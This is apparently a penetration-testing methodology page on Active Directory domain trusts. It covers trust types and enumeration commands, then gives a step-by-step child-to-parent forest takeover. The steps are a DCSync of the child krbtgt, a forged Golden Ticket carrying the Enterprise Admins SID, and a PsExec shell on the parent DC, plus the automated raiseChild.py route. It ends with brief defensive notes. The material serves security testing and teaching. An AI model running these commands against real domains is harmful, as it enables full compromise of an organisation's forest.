---
layout: book
title: "Domain Trusts and Child-to-Parent Attacks"
subtitle: "Trust types, how to enumerate them, and how a compromised child domain gives you the parent forest"
permalink: /methodology/ad-enumeration/trusts/
---

A trust lets users in one domain access resources in another. Trusts are the reason one compromised domain can become a route into others. Mapping them is a required step, because the attack that works in one domain often works in its neighbours.

## Trust types

| Type | Description |
| --- | --- |
| Parent-child | Two or more domains in the same forest. Two-way and transitive. A user in the child domain can authenticate to the parent |
| Cross-link | A trust between two child domains to speed up authentication |
| External | Non-transitive, between two domains in separate forests that have no forest trust. Uses SID filtering |
| Tree-root | Two-way and transitive, between a forest root domain and a new tree root domain |
| Forest | Transitive, between two forest root domains |
| ESAE | A bastion forest used to manage the other forests |

### Transitive and non-transitive

A transitive trust extends to the domains the trusted domain trusts. If A trusts B, and B trusts C transitively, then A trusts C. Parent-child, tree-root, forest and cross-link trusts are transitive. External and custom trusts are usually non-transitive: only the directly trusted domain is trusted.

### Direction

- **One-way.** Users in the trusted domain can access resources in the trusting domain, but not the reverse.
- **Two-way.** Users in both domains can access resources in each other.

A two-way trust is not the same as two one-way trusts: each direction is a separate attack surface.

Kerberoasting against a domain outside your main one can give you a user who is an admin in your main domain. Map every trust before you decide where to attack.

## Enumerating trusts

### Get-ADTrust

```powershell
Import-Module ActiveDirectory
Get-ADTrust -Filter *
```

`IntraForest` set to `True` means a child domain in the same forest. `ForestTransitive` set to `True` means a forest or external trust.

### PowerView

```powershell
Get-DomainTrust
Get-DomainTrustMapping
```

Example output:

```text
SourceName      : CORP.LOCAL
TargetName      : CHILD.CORP.LOCAL
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : WITHIN_FOREST
TrustDirection  : Bidirectional
```

### netdom

`netdom` is built into Windows. Query the trust direction, the DCs and the workstations:

```text
netdom query /domain:CORP.LOCAL trust
netdom query /domain:CORP.LOCAL dc
netdom query /domain:CORP.LOCAL workstation
```

The trust query shows the direction and the trusted and trusting domains. The dc query lists the domain controllers with accounts in the domain. The workstation query lists workstations and servers.

### Checking users in the child domain

PowerView can query another domain directly with `-Domain`:

```powershell
Get-DomainUser -Domain CHILD.CORP.LOCAL | select SamAccountName
```

### BloodHound

The built-in query **Map Domain Trust** draws the trust graph. The **Users with Foreign Domain Group Membership** query shows accounts from one domain that are members of groups in another.

## Child-to-parent attack

In a parent-child forest, the child domain trusts the parent. If you have full control of the child domain, you can forge a Golden Ticket that is valid in the parent. The forged ticket adds the parent's Enterprise Admins SID to the ticket's extra SIDs. The ticket is accepted in the parent because it looks like a member of Enterprise Admins.

This is the SID history attack across a parent-child boundary, and it works without any user existing in the parent.

### What you need

- The `krbtgt` NTLM hash of the child domain.
- The child domain's SID.
- The child domain's FQDN.
- A name for the forged user. The user does not need to exist.
- The SID of the parent's Enterprise Admins group (the domain SID with RID `519`).

### Step 1: DCSync the child's krbtgt

Using an account with replication rights in the child domain:

```bash
secretsdump.py CHILD.CORP.LOCAL/CHILD_ADM@CHILD_DC_IP -just-dc-user CHILD/krbtgt
```

### Step 2: find the child domain SID

`lookupsid.py` brute-forces SIDs by querying RIDs. Run it against the child DC and grep for the domain SID:

```bash
lookupsid.py CHILD.CORP.LOCAL/CHILD_ADM@CHILD_DC_IP | grep "Domain SID"
```

### Step 3: find the parent's Enterprise Admins SID

Run `lookupsid.py` against the parent DC, then grep for Enterprise Admins. The output shows the RID next to the name. Combine the parent domain SID with RID `519`:

```bash
lookupsid.py CHILD.CORP.LOCAL/CHILD_ADM@DC_IP | grep -B12 "Enterprise Admins"
```

Parent Enterprise Admins SID format: `S-1-5-21-PARENT-DOMAIN-SID-519`.

### Step 4: forge the Golden Ticket

`ticketer.py` builds a ticket with the child domain's `krbtgt` key. The `-extra-sid` option adds the parent's Enterprise Admins SID:

```bash
ticketer.py -nthash KRBTGT_HASH -domain CHILD.CORP.LOCAL -domain-sid CHILD_DOMAIN_SID -extra-sid PARENT_ENTERPRISE_ADMINS_SID hacker
```

The output is saved as `hacker.ccache`.

### Step 5: use the ticket

Point Kerberos tools at the ticket, then get a shell on the parent DC:

```bash
export KRB5CCNAME=hacker.ccache
psexec.py CHILD.CORP.LOCAL/hacker@DC01.CORP.LOCAL -k -no-pass -target-ip DC_IP
```

`-k` tells Impacket to use Kerberos, and `-no-pass` stops it from asking for a password.

## raiseChild.py

`raiseChild.py` automates the whole process. It finds the child DC, gets the forest name and the Enterprise Admins SID, gets the child `krbtgt`, forges the ticket, and logs into the parent. With `-target-exec` it opens a PsExec shell at the end:

```bash
raiseChild.py -target-exec DC_IP CHILD.CORP.LOCAL/CHILD_ADM
```

It lists the steps it runs:

1. Find the child DC through MS-NRPC.
2. Find the forest FQDN through MS-NRPC.
3. Get the Enterprise Admins SID of the forest through MS-LSAT.
4. Get the child domain's `krbtgt` credentials through MS-DRSR.
5. Create a Golden Ticket with the Enterprise Admins SID in the ExtraSids array, valid for ten years.
6. Use the ticket to log on to the forest and get the target user's details.
7. If a file was given, save the ticket in ccache format.
8. If a target was given, open a PsExec shell with the target user's privileges.

## Defensive notes

- Use SID filtering and selective authentication on every trust that does not need full access.
- Protect the `krbtgt` account in every child domain. Reset its password twice, with time between resets, after any suspected compromise.
- Limit who can DCSync in the child domain.
- Review foreign group membership. A parent-domain admin in a child local group is a finding.
